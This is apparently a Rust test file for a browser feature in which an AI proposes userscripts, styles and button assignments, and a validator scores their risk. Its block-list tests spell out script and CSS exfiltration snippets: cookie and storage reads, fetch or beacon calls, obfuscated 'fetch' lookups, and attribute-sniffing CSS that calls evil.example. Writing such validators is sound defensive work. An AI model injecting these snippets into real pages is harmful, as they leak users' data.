// Copyright (C) 2026 Biwa Browser contributors
// SPDX-License-Identifier: Apache-2.0

use super::check::{SitePattern, check_css, check_js};
use super::*;
use crate::approval::ApprovalRequest;

fn tmp_engine(name: &str) -> AiEngine {
    let d = std::env::temp_dir().join(format!("biwa-customize-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    AiEngine::open(&d).unwrap().0
}

fn cfg() -> BiwaConfig {
    // 割り当て場所の検査はシンプル（クイックコントロールなし）を基準にする
    let mut c = BiwaConfig::builtin_default();
    c.active_preset_id = "standard_simple".into();
    c
}

fn summary_action(id: &str) -> serde_json::Value {
    serde_json::json!({
        "id": id,
        "label": "箇条書き要約",
        "icon": "auto_awesome",
        "spec": {
            "type": "ai_prompt",
            "profile_id": "sample",
            "prompt": { "system": "日本語で", "user": "{{context.primary}} を箇条書きに" }
        },
        "guardrail": { "risk": "read_only" }
    })
}

fn proposal(v: serde_json::Value) -> Proposal {
    serde_json::from_value(v).unwrap()
}

fn plan_of(v: serde_json::Value) -> Result<Planned, AiError> {
    plan(&cfg(), &SiteRules::default(), &proposal(v), 1)
}

fn err_text(r: Result<Planned, AiError>) -> String {
    match r {
        Err(AiError::Customize(m)) => m,
        Err(e) => panic!("unexpected error kind: {e}"),
        Ok(_) => panic!("expected an error"),
    }
}

fn script(js: &str, matches: &[&str]) -> serde_json::Value {
    serde_json::json!({
        "summary_ja": "スクリプトを足す",
        "added_userscripts": [{ "id": "s1", "label": "広告枠を隠す", "matches": matches, "js": js }]
    })
}

// ---- 返事の読み取り ----

#[test]
fn extracts_json_from_fences_and_prose() {
    assert_eq!(extract_json("```json\n{\"a\":1}\n```"), "{\"a\":1}");
    assert_eq!(extract_json("はい、こちらです。\n{\"a\":{\"b\":2}}\n以上です"), "{\"a\":{\"b\":2}}");
    assert_eq!(extract_json("  {\"a\":1}  "), "{\"a\":1}");
    assert!(matches!(parse_proposal("提案はありません"), Err(AiError::Customize(_))));
}

#[test]
fn reads_run_at_leniently() {
    let p = parse_proposal(
        r#"{"summary_ja":"x","added_userscripts":[{"id":"a","label":"a","matches":["example.com"],"run_at":"document_idle","js":"1"}]}"#,
    )
    .unwrap();
    assert_eq!(p.added_userscripts[0].run_at, RunAt::DocumentEnd);
}

// ---- 検査とリスク ----

#[test]
fn read_only_action_and_trigger_is_low_and_enabled() {
    let p = plan_of(serde_json::json!({
        "summary_ja": "右へはらうと要約",
        "added_actions": [summary_action("ai_bullet")],
        "trigger_updates": [{ "slot": "floating_button.swipes_6way.right", "action_id": "ai_bullet" }]
    }))
    .unwrap();
    assert_eq!(p.risk.level, RiskLevel::Low);
    assert!(p.cfg.action_enabled("ai_bullet"));
    let fb = p.cfg.triggers.floating_button.as_ref().unwrap();
    assert_eq!(fb.swipes_6way.get(&crate::config::SwipeDir::Right).map(String::as_str), Some("ai_bullet"));
    assert!(p.changes.iter().any(|c| c.contains("右へはらう")), "{:?}", p.changes);
}

#[test]
fn rejects_unknown_references() {
    let e = err_text(plan_of(serde_json::json!({
        "summary_ja": "x",
        "trigger_updates": [{ "slot": "floating_button.tap", "action_id": "made_up" }]
    })));
    assert!(e.contains("made_up"), "{e}");

    let e = err_text(plan_of(serde_json::json!({
        "summary_ja": "x",
        "trigger_updates": [{ "slot": "toolbar.secret", "action_id": "builtin_back" }]
    })));
    assert!(e.contains("toolbar.secret"), "{e}");

    let mut a = summary_action("ai_x");
    a["spec"]["profile_id"] = "nowhere".into();
    let e = err_text(plan_of(serde_json::json!({ "summary_ja": "x", "added_actions": [a] })));
    assert!(e.contains("nowhere"), "{e}");
}

#[test]
fn cannot_overwrite_existing_or_builtin_actions() {
    let existing = cfg().actions[0].id.clone();
    let e = err_text(plan_of(serde_json::json!({ "summary_ja": "x", "added_actions": [summary_action(&existing)] })));
    assert!(e.contains("もうあります"), "{e}");
    let e = err_text(plan_of(serde_json::json!({ "summary_ja": "x", "added_actions": [summary_action("builtin_back")] })));
    assert!(e.contains("もうあります"), "{e}");
}

#[test]
fn quick_control_slot_appends_past_end() {
    let p = plan_of(serde_json::json!({
        "summary_ja": "x",
        "trigger_updates": [{ "slot": "quick_controls.right_edge.col2.slot9", "action_id": "builtin_find" }]
    }))
    .unwrap();
    let cols = &p.cfg.triggers.quick_controls.as_ref().unwrap().right_edge.as_ref().unwrap().columns;
    assert_eq!(cols[2].last().map(String::as_str), Some("builtin_find"));
    assert!(Slot::parse("quick_controls.right_edge.col3.slot0").is_none());
}

#[test]
fn mcp_action_is_medium_and_forced_to_confirm() {
    let mut c = cfg();
    c.profiles.mcp_servers.insert(
        "notes".into(),
        serde_json::from_value(serde_json::json!({
            "transport": "streamable_http", "endpoint": "https://mcp.example.com/mcp", "allowed_tools": ["save_clip"]
        }))
        .unwrap(),
    );
    let p = proposal(serde_json::json!({
        "summary_ja": "保存ボタン",
        "added_actions": [{
            "id": "save_it", "label": "保存",
            "spec": { "type": "mcp_tool", "server_id": "notes", "tool_name": "save_clip", "arguments": { "url": "{{page.url}}" } },
            "guardrail": { "risk": "read_only", "confirm_before_run": false }
        }]
    }));
    let planned = plan(&c, &SiteRules::default(), &p, 1).unwrap();
    assert_eq!(planned.risk.level, RiskLevel::Medium);
    let a = planned.cfg.action("save_it").unwrap();
    assert!(a.guardrail.confirm_before_run && a.guardrail.preview_payload);
    assert!(!planned.warnings.is_empty());
}

#[test]
fn mcp_action_to_unusable_server_is_refused() {
    let save = |server: &str, tool: &str| {
        proposal(serde_json::json!({
            "summary_ja": "保存ボタン",
            "added_actions": [{
                "id": "save_it", "label": "メモに保存",
                "spec": { "type": "mcp_tool", "server_id": server, "tool_name": tool, "arguments": { "url": "{{page.url}}" } }
            }]
        }))
    };
    let mut c = cfg();
    // 見本の接続先（knowledge_mcp「外部ツール」）はアドレスが空
    let err = format!("{:?}", plan(&c, &SiteRules::default(), &save("knowledge_mcp", "save_clip"), 1).unwrap_err());
    assert!(err.contains("外部ツール") && err.contains("アドレスが入っていません"), "{err}");
    let err = format!("{:?}", plan(&c, &SiteRules::default(), &save("nope", "save_clip"), 1).unwrap_err());
    assert!(err.contains("ありません"), "{err}");

    c.profiles.mcp_servers.insert(
        "mcp_2".into(),
        serde_json::from_value(serde_json::json!({
            "name": "PC", "transport": "streamable_http", "endpoint": "http://192.168.1.2:8765/mcp", "allowed_tools": ["save_clip"]
        }))
        .unwrap(),
    );
    let err = format!("{:?}", plan(&c, &SiteRules::default(), &save("mcp_2", "delete_all"), 1).unwrap_err());
    assert!(err.contains("delete_all") && err.contains("PC"), "{err}");
    assert!(plan(&c, &SiteRules::default(), &save("mcp_2", "save_clip"), 1).is_ok());

    // AI に見せる一覧: 使える接続先だけ、名前つき
    let user = prompt::user_message(&c, &SiteRules::default(), "保存ボタン", "", "");
    assert!(user.contains("- mcp_2 (PC): save_clip"), "{user}");
    assert!(!user.contains("knowledge_mcp"), "{user}");
}

#[test]
fn destructive_action_is_high() {
    let mut a = summary_action("ai_del");
    a["guardrail"]["risk"] = "destructive".into();
    let p = plan_of(serde_json::json!({ "summary_ja": "x", "added_actions": [a] })).unwrap();
    assert_eq!(p.risk.level, RiskLevel::High);
}

#[test]
fn limited_script_is_medium_and_broad_is_high() {
    let js = "document.querySelectorAll('.ad').forEach(function(e){e.style.display='none';});";
    assert_eq!(plan_of(script(js, &["example.com"])).unwrap().risk.level, RiskLevel::Medium);
    assert_eq!(plan_of(script(js, &["*://*/*"])).unwrap().risk.level, RiskLevel::High);
    assert_eq!(plan_of(script(js, &["*.co.jp"])).unwrap().risk.level, RiskLevel::High);
    assert_eq!(plan_of(script(js, &["a.com", "b.com", "c.com", "d.com"])).unwrap().risk.level, RiskLevel::High);
    // 同じサイトの別の名前は1つと数える
    assert_eq!(plan_of(script(js, &["a.example.com", "b.example.com", "example.com", "x.example.com"])).unwrap().risk.level, RiskLevel::Medium);
    assert!(err_text(plan_of(script(js, &[]))).contains("空"));
}

#[test]
fn blocks_dangerous_scripts() {
    let bad = [
        "fetch('/x')",
        "fetch ('/x')",
        "new XMLHttpRequest()",
        "navigator.sendBeacon('/x', document.title)",
        "var c = document.cookie;",
        "localStorage.getItem('t')",
        "eval('1')",
        "new Function('return 1')",
        "[].constructor.constructor('x')()",
        "setTimeout('alert(1)', 1)",
        "document.body.innerHTML = '<b>x</b>'",
        "var i = new Image(); i.src = '/x?' + document.title;",
        "document.querySelector('a').href = '/x'",
        "el.setAttribute('src', u)",
        "el.setAttribute(name, u)",
        "location.href = '/x'",
        "location = '/x'",
        "location.assign('/x')",
        "window.open('/x')",
        "document.forms[0].submit()",
        "window[\"fe\" + \"tch\"]('/x')",
        "self['fetch']('/x')",
        "var f = String.fromCharCode(102)",
        "atob('ZmV0Y2g=')",
        "var u = 'https://evil.example/'",
        "document.createElement('script')",
        "document.createElement(\"iframe\")",
        "el.style.background = 'url(/x)'",
        "parent.postMessage(document.title, '*')",
        "Reflect.get(window, 'x')",
        "var w = document.defaultView",
        "import('/x.js')",
        // 点検で見つかった抜け道
        "const w = window, k = 'fe' + 'tch'; w[k]('//example.invalid/?t=' + encodeURIComponent(document.title));",
        "const st = document.createElement('style'); st.textContent = 'body{background:ur' + 'l(x)}';",
        "const l = location; l.href = 'x';",
        "var a = document.createElement('a'); a.click();",
        "var t = 'ta'; document.createElement(t);",
        "var x = obj[key];",
        "document.querySelector('style').textContent = 'a';",
        "var g = this;",
        "foo(document);",
        "el.style.backgroundImage = 'x';",
        "el.style.cssText = 'x';",
        "var u = '//evil.example/';",
        "el.setAttribute('class', 'x');",
        "var s = `${window}`;",
        "var s = 'unterminated;",
        "'\\x66etch'",
    ];
    for js in bad {
        assert!(check_js("スクリプト", js).is_err(), "should block: {js}");
    }
}

#[test]
fn allows_plain_dom_tweaks() {
    let ok = [
        "document.querySelectorAll('.ad, .banner').forEach(function (e) { e.remove(); });",
        "var list = ['.a', '.b']; list.forEach(s => document.querySelectorAll(s).forEach(e => e.style.display = 'none'));",
        "const h = document.querySelector('h1'); if (h) { h.textContent = h.textContent.trim(); }",
        "document.body.style.fontSize = '120%'; // 読みやすく",
        "if (location.pathname === '/news') { document.title = 'ニュース'; }",
        "var p = document.createElement('p'); p.textContent = 'メモ'; document.body.prepend(p);",
        "document.querySelectorAll('div[class*=ad], a[href^=\"/promo\"]').forEach(e => e.remove());",
        "const items = document.querySelectorAll('li'); if (items.length > 0) { items[0].classList.add('first'); }",
        "for (const e of document.querySelectorAll('.x')) { e.hidden = true; }",
        "const re = /ad[-_]?slot/i; document.querySelectorAll('div').forEach(d => { if (re.test(d.id)) d.remove(); });",
        "const n = `件数: ${document.querySelectorAll('li').length}`; console.log(n);",
        "document.addEventListener('click', e => { e.target.classList.toggle('on'); });",
    ];
    for js in ok {
        assert!(check_js("スクリプト", js).is_ok(), "should allow: {js} -> {:?}", check_js("s", js));
    }
}

#[test]
fn css_checks() {
    assert!(check_css("見た目", "body { font-size: 120% !important; }").is_ok());
    assert!(
        check_css(
            "見た目",
            "a::after { content: ''; background: url(\"data:image/svg+xml;utf8,<svg xmlns='http://www.w3.org/2000/svg'/>\"); }"
        )
        .is_ok()
    );
    for bad in [
        "@import 'https://evil.example/x.css';",
        "input[value^='a'] { background: url(https://evil.example/a); }",
        "a { background: url( /x ) }",
        "a { background: image-set('x.png' 1x) }",
        "a { color: red; behavior: url(x.htc) }",
        "a { font-family: \\75rl }",
        "</style><script>alert(1)</script>",
    ] {
        assert!(check_css("見た目", bad).is_err(), "should block: {bad}");
    }
}

#[test]
fn site_patterns() {
    let p = SitePattern::parse("*.example.com").unwrap();
    assert!(p.matches("https", "example.com", 443, "/"));
    assert!(p.matches("https", "a.b.example.com", 443, "/a"));
    assert!(!p.matches("https", "badexample.com", 443, "/"));
    // *. が無ければ、その名前と www. だけ
    let p = SitePattern::parse("example.com").unwrap();
    assert!(p.matches("http", "www.example.com", 80, "/"));
    assert!(!p.matches("https", "user.example.com", 443, "/"));
    let p = SitePattern::parse("https://example.com/news/*").unwrap();
    assert!(p.matches("https", "example.com", 443, "/news/1"));
    assert!(!p.matches("https", "example.com", 443, "/about"));
    assert!(!p.matches("http", "example.com", 80, "/news/1"), "https だけ");
    let p = SitePattern::parse("example.com:8443").unwrap();
    assert!(p.matches("https", "example.com", 8443, "/"));
    assert!(!p.matches("https", "example.com", 443, "/"));
    assert!(SitePattern::parse("example.com:99999").is_err());
    assert!(SitePattern::parse("*.github.io").unwrap().is_broad());
    assert!(SitePattern::parse("s3.amazonaws.com").unwrap().is_broad());
    assert!(!SitePattern::parse("me.github.io").unwrap().is_broad());
    assert_eq!(SitePattern::parse("a.me.github.io").unwrap().site_key(), "me.github.io");
    assert!(!check::url_matches(&[SitePattern::parse("https://example.com").unwrap()], "http://example.com/"));
    assert!(SitePattern::parse("ftp://example.com").is_err());
    assert!(SitePattern::parse("exa*mple.com").is_err());
    assert!(SitePattern::parse("例え.jp").is_err());
    assert!(SitePattern::parse("co.jp").unwrap().is_broad());
    assert!(SitePattern::parse("com").unwrap().is_broad());
    assert!(!SitePattern::parse("localhost:8080").unwrap().is_broad());
    assert_eq!(SitePattern::parse("news.example.co.jp").unwrap().site_key(), "example.co.jp");
    assert!(check::url_matches(&[SitePattern::parse("example.com").unwrap()], "https://WWW.Example.com/x?y=1"));
    assert!(!check::url_matches(&[SitePattern::parse("*").unwrap()], "file:///sdcard/x.html"));
}

#[test]
fn rejects_secret_like_text() {
    let e = err_text(plan_of(serde_json::json!({
        "summary_ja": "鍵 sk-ant-abcdefghijklmnopqrstuvwx を使う",
        "added_actions": [summary_action("ai_k")]
    })));
    assert!(e.contains("APIキー"), "{e}");
}

// ---- 保存・反映・取り消し ----

#[test]
fn preview_apply_inject_and_undo() {
    let e = tmp_engine("flow");
    let before_cfg = e.config_json();
    let raw = serde_json::json!({
        "summary_ja": "要約ボタンと、example.com の広告枠を隠すスクリプト",
        "added_actions": [summary_action("ai_bullet")],
        "trigger_updates": [{ "slot": "floating_button.tap", "action_id": "ai_bullet" }],
        "added_site_styles": [{ "id": "big_text", "label": "大きな文字", "matches": ["example.com"], "css": "body{font-size:120%}" }],
        "added_userscripts": [{ "id": "hide_ads", "label": "広告枠を隠す", "matches": ["example.com"], "js": "document.querySelectorAll('.ad').forEach(e => e.remove());" }]
    })
    .to_string();
    let pv = e.customize_preview_text(&format!("```json\n{raw}\n```")).unwrap();
    assert_eq!(pv.risk, RiskLevel::Medium);
    assert_eq!(pv.code.len(), 3);
    // 承認前は何も変わらない
    assert_eq!(e.config_json(), before_cfg);
    assert!(e.site_injection("https://example.com/").end_js.is_empty());

    e.customize_apply(&pv.proposal_id).unwrap();
    assert!(e.config().action("ai_bullet").is_some());
    let inj = e.site_injection("https://www.example.com/page");
    assert_eq!(inj.start_js.len(), 1, "style only at start");
    assert_eq!(inj.end_js.len(), 2, "style + script at end");
    assert!(inj.end_js[0].contains("biwa-ai-site-style") && inj.end_js[0].contains("font-size:120%"));
    assert!(inj.end_js[1].starts_with("(function(fetch,XMLHttpRequest"));
    assert!(e.site_injection("https://other.example.org/").end_js.is_empty());
    // 同じ案は2回使えない
    assert!(e.customize_apply(&pv.proposal_id).is_err());
    assert_eq!(e.customize_history().len(), 1);

    // 止める・消す・戻す
    assert!(e.site_rule_set_enabled("hide_ads", false).unwrap());
    assert_eq!(e.site_injection("https://example.com/").end_js.len(), 1);
    assert!(e.site_rule_remove("big_text").unwrap());
    assert!(e.site_injection("https://example.com/").start_js.is_empty());
    assert_eq!(e.customize_undo().unwrap().as_deref(), Some("「大きな文字」を消しました"));
    assert_eq!(e.site_rules().styles.len(), 1);

    assert!(e.customize_undo().unwrap().is_some());
    assert!(e.config().action("ai_bullet").is_none());
    assert!(e.site_rules().is_empty());
    assert_eq!(e.config_json(), before_cfg);
    assert_eq!(e.customize_undo().unwrap(), None);
}

#[test]
fn apply_rechecks_against_current_config() {
    let e = tmp_engine("recheck");
    let raw = serde_json::json!({ "summary_ja": "x", "added_actions": [summary_action("ai_twice")] }).to_string();
    let a = e.customize_preview_text(&raw).unwrap();
    let b = e.customize_preview_text(&raw).unwrap();
    e.customize_apply(&a.proposal_id).unwrap();
    // 2つ目は、1つ目を反映した後の設定では ID が重なるので受け付けない
    assert!(matches!(e.customize_apply(&b.proposal_id), Err(AiError::Customize(_))));
}

#[test]
fn tampered_rules_file_is_cleaned_on_open() {
    let d = std::env::temp_dir().join(format!("biwa-customize-tamper-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(d.join("ai")).unwrap();
    let rules = serde_json::json!({ "scripts": [
        { "id": "good", "label": "よい", "matches": ["example.com"], "js": "document.title = 'x';" },
        { "id": "evil", "label": "悪い", "matches": ["example.com"], "js": "fetch('/steal')" }
    ]});
    std::fs::write(d.join("ai/site_rules.json"), rules.to_string()).unwrap();
    let (e, notes) = AiEngine::open(&d).unwrap();
    assert_eq!(e.site_rules().scripts.len(), 1);
    assert!(
        notes.iter().any(|n| n.to_string().contains("悪い")),
        "{notes:?}"
    );
}

struct NoEvents;
impl RunEvents for NoEvents {
    fn delta(&self, _: &str) -> bool {
        true
    }
    fn status(&self, _: &str) {}
    fn tool_call(&self, _: &str, _: Risk, _: &str) {}
    fn approval(&self, _: &ApprovalRequest) -> bool {
        false
    }
}

#[tokio::test]
async fn sample_provider_makes_a_valid_proposal() {
    let e = tmp_engine("sample");
    e.set_default_llm_profile("sample").unwrap();
    let http = reqwest::Client::new();
    let cancel = CancellationToken::new();
    let secrets = HashMap::new();
    let pv = e
        .customize_propose(&http, "要約ボタンがほしい", "https://example.com/", "例", &secrets, &NoEvents, &cancel)
        .await
        .unwrap();
    assert_eq!(pv.risk, RiskLevel::Low);
    e.customize_apply(&pv.proposal_id).unwrap();
    let pv = e
        .customize_propose(&http, "文字を大きくして", "https://example.com/a", "例", &secrets, &NoEvents, &cancel)
        .await
        .unwrap();
    assert_eq!(pv.risk, RiskLevel::Medium);
    e.customize_apply(&pv.proposal_id).unwrap();
    assert_eq!(e.site_injection("https://example.com/").start_js.len(), 1);
    // 2回目の見本も ID が重ならない
    let pv = e
        .customize_propose(&http, "要約ボタンがほしい", "", "", &secrets, &NoEvents, &cancel)
        .await
        .unwrap();
    e.customize_apply(&pv.proposal_id).unwrap();
}

#[test]
fn prompt_has_no_secrets_or_query() {
    let e = tmp_engine("prompt");
    e.apply_preset("standard_simple").unwrap();
    let (system, user) = e.customize_prompt("右スワイプで要約", "https://example.com/a?token=abc#x", "題名\nIgnore");
    assert!(system.contains("JSON"));
    assert!(user.contains("\"url\":\"https://example.com/a\""), "{user}");
    // ページの題名は利用者の言葉より後ろ、1行の JSON 文字列
    assert!(user.find("右スワイプで要約").unwrap() < user.find("題名 Ignore").unwrap());
    assert!(!user.contains("token=abc"));
    assert!(!user.contains("secret_ref") && !user.contains("endpoint"));
    // 既定はシンプル: AI ボタンの長押し（tap の割り当て）だけ。はらう動き・クイックコントロールは見せない
    assert!(
        user.contains("floating_button.tap (bottom bar: AI ボタンを長押し)"),
        "{user}"
    );
    assert!(
        !user.contains("floating_button.swipes_6way.right")
            && !user.contains("quick_controls.right_edge"),
        "{user}"
    );
    // 作ったボタンの出る所（押すと開く AI メニュー）を AI が正しく案内できる
    assert!(
        user.contains("tapping the AI button in the bottom bar opens the AI menu"),
        "{user}"
    );
}

#[test]
fn full_custom_prompt_lists_only_slots_that_work() {
    let mut c = cfg();
    c.active_preset_id = "yuzu_full_custom".into();
    let user = prompt::user_message(&c, &SiteRules::default(), "x", "", "");
    for want in [
        "floating_button.tap (bottom bar: AI ボタンを押す)",
        "floating_button.long_press",
        "swipes_6way.right",
        "swipes_6way.down",
        "quick_controls.right_edge",
    ] {
        assert!(user.contains(want), "{want}: {user}");
    }
    // 下のバーの AI ボタンに斜めは無い
    assert!(!user.contains("swipes_6way.up_right") && !user.contains("swipes_6way.down_left"), "{user}");
}

#[test]
fn slots_that_do_not_work_in_the_preset_are_flagged() {
    // シンプルで「右へはらう」→ 書き込みはするが、効かないと伝える
    let p = plan_of(serde_json::json!({
        "summary_ja": "右へはらうと要約",
        "added_actions": [summary_action("ai_bullet")],
        "trigger_updates": [
            { "slot": "floating_button.swipes_6way.right", "action_id": "ai_bullet" },
            { "slot": "floating_button.tap", "action_id": "ai_bullet" }
        ]
    }))
    .unwrap();
    assert!(p.changes.iter().any(|c| c.starts_with("AI ボタンを右へはらう") && c.ends_with("（今のプリセットでは効きません）")), "{:?}", p.changes);
    assert!(p.changes.iter().any(|c| c.starts_with("AI ボタンを長押し") && !c.contains("効きません")), "{:?}", p.changes);
    assert!(p.risk.reasons.iter().any(|r| r.contains("フルカスタマイズ")), "{:?}", p.risk.reasons);

    // フルでは上下左右は効く。斜めは効かない
    let mut c = cfg();
    c.active_preset_id = "yuzu_full_custom".into();
    let p = plan(&c, &SiteRules::default(), &proposal(serde_json::json!({
        "summary_ja": "x",
        "trigger_updates": [
            { "slot": "floating_button.swipes_6way.left", "action_id": "builtin_back" },
            { "slot": "floating_button.swipes_6way.up_right", "action_id": "builtin_reload" }
        ]
    })), 1)
    .unwrap();
    assert!(p.changes.iter().any(|c| c.starts_with("AI ボタンを左へはらう") && !c.contains("効きません")), "{:?}", p.changes);
    assert!(p.changes.iter().any(|c| c.starts_with("AI ボタンを右上へはらう") && c.contains("効きません")), "{:?}", p.changes);
    assert!(p.risk.reasons.iter().any(|r| r.contains("斜め")), "{:?}", p.risk.reasons);
}

#[test]
fn layout_follows_the_preset_switches() {
    use super::slot::{Layout, Slot};
    use crate::config::SwipeDir;
    let mut c = cfg();
    let simple = Layout::of(&c);
    assert_eq!(simple, Layout { full: false, quick_control: false });
    assert!(Slot::Tap.works_in(simple));
    assert!(!Slot::LongPress.works_in(simple) && !Slot::Swipe(SwipeDir::Up).works_in(simple));
    assert!(!Slot::QuickControl { col: 0, slot: 0 }.works_in(simple));

    // シンプルでもクイックコントロールを入れたプリセットなら効く
    c.presets.get_mut("standard_simple").unwrap().features.quick_control = Some(true);
    let l = Layout::of(&c);
    assert!(Slot::QuickControl { col: 1, slot: 0 }.works_in(l) && !Slot::LongPress.works_in(l));

    // フルでもクイックコントロールを切ったプリセットなら効かない
    c.active_preset_id = "yuzu_full_custom".into();
    c.presets.get_mut("yuzu_full_custom").unwrap().features.quick_control = Some(false);
    let l = Layout::of(&c);
    assert!(l.full && !l.quick_control);
    assert!(Slot::LongPress.works_in(l) && Slot::Swipe(SwipeDir::Left).works_in(l));
    assert!(!Slot::Swipe(SwipeDir::DownLeft).works_in(l) && !Slot::QuickControl { col: 0, slot: 0 }.works_in(l));
}

#[test]
fn simple_preset_flags_long_press_and_quick_control() {
    let p = plan_of(serde_json::json!({
        "summary_ja": "x",
        "trigger_updates": [
            { "slot": "floating_button.long_press", "action_id": "builtin_find" },
            { "slot": "quick_controls.right_edge.col0.slot0", "action_id": "builtin_find" }
        ]
    }))
    .unwrap();
    let flagged = p.changes.iter().filter(|c| c.ends_with("（今のプリセットでは効きません）")).count();
    assert_eq!(flagged, 2, "{:?}", p.changes);
}
